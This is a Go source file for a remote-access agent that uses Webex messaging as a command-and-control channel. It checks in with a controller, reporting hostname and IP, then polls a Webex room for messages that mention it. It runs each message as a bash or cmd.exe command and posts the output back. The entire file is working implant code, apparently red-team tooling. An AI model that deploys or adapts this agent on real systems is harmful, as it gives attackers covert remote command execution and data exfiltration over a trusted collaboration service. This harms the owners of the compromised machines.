package main

import (
    "fmt"
    // "log"
	"flag"
    "os"
	"os/exec"
	"strings"
	"time"
	"net"
	"regexp"
	"os/signal"
	"syscall"
	"context"
	"runtime"

    "github.com/tejzpr/webex-go-sdk/v2"
	"github.com/tejzpr/webex-go-sdk/v2/messages"
	"github.com/tejzpr/webex-go-sdk/v2/rooms"
	"github.com/tejzpr/webex-go-sdk/v2/people"
)

var (
	accessToken = ""
)

func RunCommand(cmd string) string {
    shell := "bash"
    shell_arg := "-c"

    if runtime.GOOS == "windows" {
        shell = "cmd.exe"
        shell_arg = "/C"
    }
	
	myCmd := exec.Command(shell, shell_arg, cmd)
	cmdOut, err := myCmd.Output()
    if err != nil {
        // fmt.Println("Error with cmd: " + err.Error() + " " + cmd)
		return "Error with cmd: " + err.Error() + " " + cmd
    } else {
        // fmt.Println(string(cmdOut))
		return string(cmdOut)
    }
}

func Sleep(seconds int) {
	time.Sleep(time.Duration(seconds) * time.Second)
}

func SendMessageToRoom(client *webex.WebexClient, roomID string, text string, personEmail string) bool {
	var message *messages.Message
	if personEmail != "" {
		message = &messages.Message{
			RoomID: roomID,
			Markdown: "<@personEmail:" + personEmail + "> " + text,
		}
	} else {
		message = &messages.Message{
			RoomID: roomID,
			Text: text,
		}
	}

	_, err := client.Messages().Create(message)
	if err != nil {
		fmt.Printf("Error sending message: %v\n", err)
		return false
	}

	return true
	// fmt.Printf("Message sent: ID=%s\n", createdMessage.ID)
}

func SendMessageToPersonByEmail(client *webex.WebexClient, personEmail string, text string) bool {
	message := &messages.Message{
		ToPersonEmail: personEmail,
		Text: text,
	}

	_, err := client.Messages().Create(message)
	if err != nil {
		fmt.Printf("Error sending message: %v\n", err)
		return false
	}

	return true
	// fmt.Printf("Message sent: ID=%s\n", createdMessage.ID)
}

func DeleteRoom(client *webex.WebexClient, roomID string) {
	err := client.Rooms().Delete(roomID)
	if err != nil {
		fmt.Printf("Error deleting room: %v\n", err)
	}

	fmt.Println("Room deleted successfully")
}

func getEthernetOrWirelessIP() (string, string, error) {
    interfaces, err := net.Interfaces()
    if err != nil {
        return "", "", err
    }
    
    var ethernetIP, wirelessIP string
    
    for _, iface := range interfaces {
        // Skip loopback and down interfaces
        if iface.Flags&net.FlagLoopback != 0 || iface.Flags&net.FlagUp == 0 {
            continue
        }
        
        // Check interface name patterns
        name := strings.ToLower(iface.Name)
        
        // Get addresses
        addrs, err := iface.Addrs()
        if err != nil {
            continue
        }
        
        // Find IPv4 address
        for _, addr := range addrs {
            ipNet, ok := addr.(*net.IPNet)
            if !ok {
                continue
            }
            
            ip := ipNet.IP
            if ip.To4() != nil && !ip.IsLoopback() {
                // Determine interface type
                if strings.Contains(name, "eth") || 
                   strings.Contains(name, "ethernet") || 
                   strings.Contains(name, "en") {
                    ethernetIP = ip.String()
                } else if strings.Contains(name, "wlan") || 
                          strings.Contains(name, "wireless") || 
                          strings.Contains(name, "wi-fi") || 
                          strings.Contains(name, "wifi") {
                    wirelessIP = ip.String()
                }
                break // Take first IPv4 address per interface
            }
        }
    }
    
    return ethernetIP, wirelessIP, nil
}

func CheckServerConnection(client *webex.WebexClient, controllerroomID string) string {
	options := &rooms.ListOptions{}
	page, err := client.Rooms().List(options)
	if err != nil {
		fmt.Printf("Error listing rooms: %v\n", err)
	}

    pattern := `AG-(?:[a-fA-F0-9]{16}|\d{10,19})`
    re := regexp.MustCompile(pattern)
    
    // Search through messages
    for _, room := range page.Items {
        agentID := re.FindString(room.Title)
        if agentID != "" {
            fmt.Printf("[+] Found agent ID in room: %s\n", agentID)
            return room.ID
        }
    }

	return ""
}

func main() {
    if accessToken == "" {
        fmt.Printf("[!] WEBEX_ACCESS_TOKEN is required\n")
		os.Exit(1)
    }

	controller := flag.String("controller", "", "The controller email address")

	flag.Parse()

	if *controller == "" {
		fmt.Printf("Controller email address is required. Use --controller flag.\n")
		os.Exit(1)
	}
	
    // Create client
    client, err := webex.NewClient(accessToken, nil)
    if err != nil {
        fmt.Print("Error creating client: %v\n", err)
    }

    // Get my own details
    me, err := client.People().GetMe()
    if err != nil {
        fmt.Print("Error getting my details: %v\n", err)
    }

    fmt.Printf("[+] Authenticated as %s!\n", me.DisplayName)

	// Find the controller room
	var controllername string

	options1 := &people.ListOptions{
    	Email: *controller, // Can be a partial match
	}
	page1, err := client.People().List(options1)
	if err != nil {
		fmt.Printf("Error listing people: %v\n", err)
	}

	for _, person := range page1.Items {
		// fmt.Printf("Found: %s (%s)\n", person.DisplayName, person.Emails[0])
		fmt.Printf("[*] Found controller %s (%s)\n", person.DisplayName, person.Emails[0])

		if person.Emails[0] == *controller {
			controllername = person.DisplayName
		}
	}

	// fmt.Println("\nListing rooms...")
	options2 := &rooms.ListOptions{
		Max: 10,
	}
	page2, err := client.Rooms().List(options2)
	if err != nil {
		fmt.Printf("Error listing rooms: %v\n", err)
	}

	var controllerroomID string
	hostname, err := os.Hostname()

	// fmt.Printf("Found %d rooms:\n", len(page2.Items))
	for _, r := range page2.Items {
		// fmt.Printf("%d. %s (ID: %s)\n", i+1, r.Title, r.ID)

		if r.Title == controllername {
			controllerroomID = r.ID
			fmt.Printf("[*] Found the controller room at %s\n", controllerroomID)
			break
		}
	}

	// Check-in
	ethIP, wirelessIP, err := getEthernetOrWirelessIP()
	messageText := "CONNECT " + hostname + " "
	if ethIP != "" {
		messageText = messageText + ethIP
	} else if wirelessIP != "" {
		messageText = messageText + wirelessIP
	}

	if !SendMessageToPersonByEmail(client, *controller, messageText) {
		fmt.Println("[-] Unable to check in with controller.")
	}
	fmt.Println("[+] Checked in!")
	fmt.Println("[*] Finding the agent room...")

	var lastCmdID string
	var agentRoomID string
	// Setup the signal channel and listen to termination
	ctx, cancel := context.WithCancel(context.Background())
	quit := make(chan os.Signal, 1)
	signal.Notify(quit, os.Interrupt, syscall.SIGTERM)

	go func() {
		for {
			select {
			case <-ctx.Done():
				// If the context is cancelled (via the main thread), exit the loop
				fmt.Println("[!] Polling loop received context signal, stopping.")
				return
			default:
				// Continue with polling logic
			}

			// Sleep for 20 seconds
			Sleep(20)

			// Check Connection
			if agentRoomID == "" {
				agentRoomID = CheckServerConnection(client, controllerroomID)
				continue
			}

			options2 := &messages.ListOptions{
				RoomID: agentRoomID,
				MentionedPeople: "me",
			}
			page2, _ := client.Messages().List(options2)

			if len(page2.Items) == 0 {
				continue
			}

			CurrentMessage := page2.Items[0]

			if CurrentMessage.ID == lastCmdID {
				continue
			}

			CurrentCmd := strings.Replace(CurrentMessage.Text, me.DisplayName, "", 1)
			CurrentCmd = strings.TrimSpace(CurrentCmd)
			// fmt.Println(CurrentCmd)
			output := RunCommand(CurrentCmd)
			SendMessageToRoom(client, agentRoomID, output, "")

			lastCmdID = CurrentMessage.ID
		}
	}()

	// Main Thread Blocks on Signal Channel
	sig := <-quit // Execution stops here until a signal (Ctrl+C or SIGTERM) is received

	// Disconnect
	fmt.Printf("\n[!] Caught signal: %s. Initiating graceful shutdown...\n", sig)
	
	// tell the polling goroutine to stop
	cancel()

	// Perform the Disconnect Action
	if !SendMessageToRoom(client, agentRoomID, "DISCONNECT", *controller) {
		fmt.Println("[-] Unable to send disconnection message to agent room")
	}
	fmt.Println("[*] Disconnected. Exiting.")
} 